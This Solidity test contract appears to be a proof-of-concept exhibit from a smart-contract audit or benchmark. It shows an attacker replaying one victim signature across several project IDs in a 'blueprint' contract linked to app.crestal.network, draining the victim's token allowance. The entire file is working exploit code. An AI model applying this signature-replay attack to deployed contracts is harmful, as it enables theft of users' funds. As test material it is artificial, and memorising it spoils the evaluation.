// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_366_L06_r1 is ExhibitHarness {
    uint256 constant VICTIM_PK = 0xA11CE;
    address victim;
    address attacker = address(0xB0B);
    uint256 constant COST = 1e18;
    uint256 constant ALLOWANCE = 100e18;
    string constant PROPOSAL = "base64Proposal";
    string constant SERVER = "app.crestal.network";

    function _setup() private {
        victim = vm.addr(VICTIM_PK);
        mockToken.mint(victim, ALLOWANCE);
        vm.prank(victim);
        mockToken.approve(address(blueprint), ALLOWANCE);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
    }

    function _sign(bytes32 pid) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, PROPOSAL, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _setup();

        bytes32 p1 = keccak256("project-1");
        bytes memory sig = _sign(p1);

        // Attacker submits the victim's signed request once.
        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(
            p1, PROPOSAL, address(0), SERVER, address(mockToken), sig
        );

        // Replay the same signature against distinct projectIds.
        uint256 successes;
        for (uint256 i = 2; i <= 5; i++) {
            bytes32 pid = keccak256(abi.encode("project", i));
            vm.prank(attacker);
            try blueprint.createAgentWithTokenWithSig(
                pid, PROPOSAL, address(0), SERVER, address(mockToken), sig
            ) {
                successes++;
            } catch {}
        }

        assertEq(successes, 4, "signature replay did not succeed");
        assertEq(
            mockToken.balanceOf(victim),
            ALLOWANCE - 5 * COST,
            "victim allowance not drained by replays"
        );
    }
}
